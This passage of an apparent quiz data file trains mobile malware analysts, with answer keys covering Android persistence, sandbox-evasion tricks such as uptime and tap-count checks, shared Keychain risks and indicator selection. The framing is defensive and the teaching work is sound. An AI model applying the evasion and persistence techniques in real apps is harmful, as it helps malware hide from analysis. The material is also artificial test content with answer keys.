      ],
      e: "C2 must be able to change over time: network, push messages or SMS.",
    },
    {
      id: "m-persist.1", d: "malware",
      q: "A \"QR scanner\" app declares a BOOT_COMPLETED receiver, disables its launcher icon after the first run, and requests Device Admin. What is the BEST summary for the report?",
      o: [
        "Normal behaviour for scanner apps",
        "A performance issue: starting at boot slows the phone",
        "A privacy issue only: the camera permission is risky",
        "Persistence and anti-removal",
      ],
      a: 3,
      x: [
        "None of these three is needed to scan QR codes.",
        "It does slow the phone, but that misses the point entirely.",
        "Camera is expected for this app. The listed behaviours are the problem.",
        "Correct. Name all three techniques. Together they show intent to persist and hide.",
      ],
      e: "Name every technique you see, and explain why the app's job doesn't need it.",
    },
    {
      id: "m-persist.2", d: "malware",
      q: "Why does malware want Device Administrator rights?",
      o: [
        "To read other apps' private files",
        "To block uninstall, and lock or wipe the device",
        "To get root access",
        "To bypass Google Play Protect scanning and hide from the list of installed apps",
      ],
      a: 1,
      x: [
        "Device admin doesn't break the sandbox.",
        "Correct. Admin apps can't be uninstalled until the admin is removed. Policies also allow locking the screen or wiping the device (ransomware).",
        "Device admin is not root.",
        "Play Protect can still scan and flag it.",
      ],
      e: "Device admin is about policies and staying installed, not privileges inside the sandbox.",
    },
    {
      id: "m-persist.3", d: "malware", k: "text", ci: true,
      q: "Type the full intent action string a receiver must declare to run after the phone boots.",
      ans: ["android.intent.action.BOOT_COMPLETED"],
      e: "`android.intent.action.BOOT_COMPLETED`, together with the permission `android.permission.RECEIVE_BOOT_COMPLETED`.",
    },
    {
      id: "m-evade.1", d: "malware",
      q: "A sample behaves perfectly in your 5-minute sandbox run, but on a test phone used for a week it starts sending SMS. jadx shows `elapsedRealtime()` and a launch counter checked before the payload runs. What is this?",
      o: [
        "A bug in the sandbox",
        "A licence check that waits for the purchase to sync from the store",
        "Sandbox evasion",
        "Battery optimisation",
      ],
      a: 2,
      x: [
        "The sandbox did what it was built for. The sample avoided it on purpose.",
        "Licence checks verify purchases, not uptime and launch counts.",
        "Correct. Fresh boots and single launches look like sandboxes, so it waits (T1633.001).",
        "Battery logic doesn't gate SMS sending on launch counts.",
      ],
      e: "Hook the checks, or run longer with real-looking activity, to make it show its behaviour.",
    },
    {
      id: "m-evade.2", d: "malware", k: "two",
      q: "Which TWO checks are typical automated-sandbox evasion (rather than root detection)?",
      o: [
        "Looking for `/system/xbin/su`",
        "Requiring a minimum number of real user taps before acting",
        "Checking that accelerometer values vary over time",
        "Looking for the Magisk Manager package",
      ],
      a: [1, 2],
      x: [
        "That's root detection.",
        "Correct. Automated runs have no human, so few taps.",
        "Correct. Emulators often report constant sensor values.",
        "That's root detection.",
      ],
      e: "Evasion asks \"is a real person using a real phone?\". Root detection asks \"is the phone modified?\".",
    },
    {
      id: "m-evade.3", d: "malware",
      q: "Which iOS malware technique fits BEST with \"several apps from the same developer team share one Keychain access group\"?",
      o: [
        "Reading shared Keychain items",
        "Overlay attacks with SYSTEM_ALERT_WINDOW drawn over the other apps",
        "DexClassLoader payloads",
        "Device Admin persistence",
      ],
      a: 0,
      x: [
        "Correct. A malicious or compromised app in the same team group can read the shared items.",
        "That's an Android permission. iOS has no overlay equivalent.",
        "That's Android-only (dex).",
        "That's an Android API.",
      ],
      e: "Shared access groups widen who can read a Keychain item. Keep them to what is really needed.",
    },
    {
      id: "m-ioc.1", d: "malware",
      q: "A malware family re-signs every build with the same key but changes the package name and code each time. Which IOC finds ALL its builds?",
      o: [
        "The APK's SHA-256",
        "The package name",
        "The `INTERNET` permission in its manifest",
        "The signing certificate's SHA-256",
      ],
      a: 3,
      x: [
        "That changes with every build.",
        "The scenario says it changes.",
        "Every network app has it, so it's not specific.",
        "Correct. Same key means same certificate fingerprint across all builds.",
      ],
      e: "Signing certificates link builds. Hashes identify one build.",
    },
    {
      id: "m-ioc.2", d: "malware", k: "text", ci: true,
      q: "From this output, type the signing certificate's SHA-256 digest exactly.",
      out: "$ apksigner verify --print-certs torchlight.apk\nSigner #1 certificate DN: CN=Dev, OU=Mobile, O=Torch\nSigner #1 certificate SHA-256 digest: 4b8e0c2d9f1a7e36b5c40d8f2e19a6b3c7d05e4f81a2b9c6d3e07f5a1b4c8d2e9\nSigner #1 certificate SHA-1 digest: 9a1c4e0b7d2f36a85c19e0b4d7f2a63c8e15b09d\nSigner #1 certificate MD5 digest: 3e7a0c91b5d24f68a0e3c7b19d52f4a6",
      ans: ["4b8e0c2d9f1a7e36b5c40d8f2e19a6b3c7d05e4f81a2b9c6d3e07f5a1b4c8d2e9"],
      e: "Take the line that says SHA-256 (64 hex characters), not SHA-1 (40) or MD5 (32). Hex is not case-sensitive.",
    },
    {
      id: "m-ioc.3", d: "malware", k: "two",
      q: "Which TWO make GOOD IOCs for a malicious APK?",
      o: [
        "The C2 hostname `gate.torchlight.example`",
        "The class `com.google.android.gms.common.api.GoogleApiClient`",
        "The dropped file path `code_cache/p.dat` together with its SHA-256",
        "The fact that it targets Android 9",
      ],
      a: [0, 2],
      x: [
        "Correct. Specific to this actor, and blockable.",
        "Present in thousands of good apps.",
        "Correct. Specific, and checkable during forensics.",
        "Millions of phones run Android 9.",
      ],
      e: "Good IOCs are specific and exact.",
    },
  ],
});
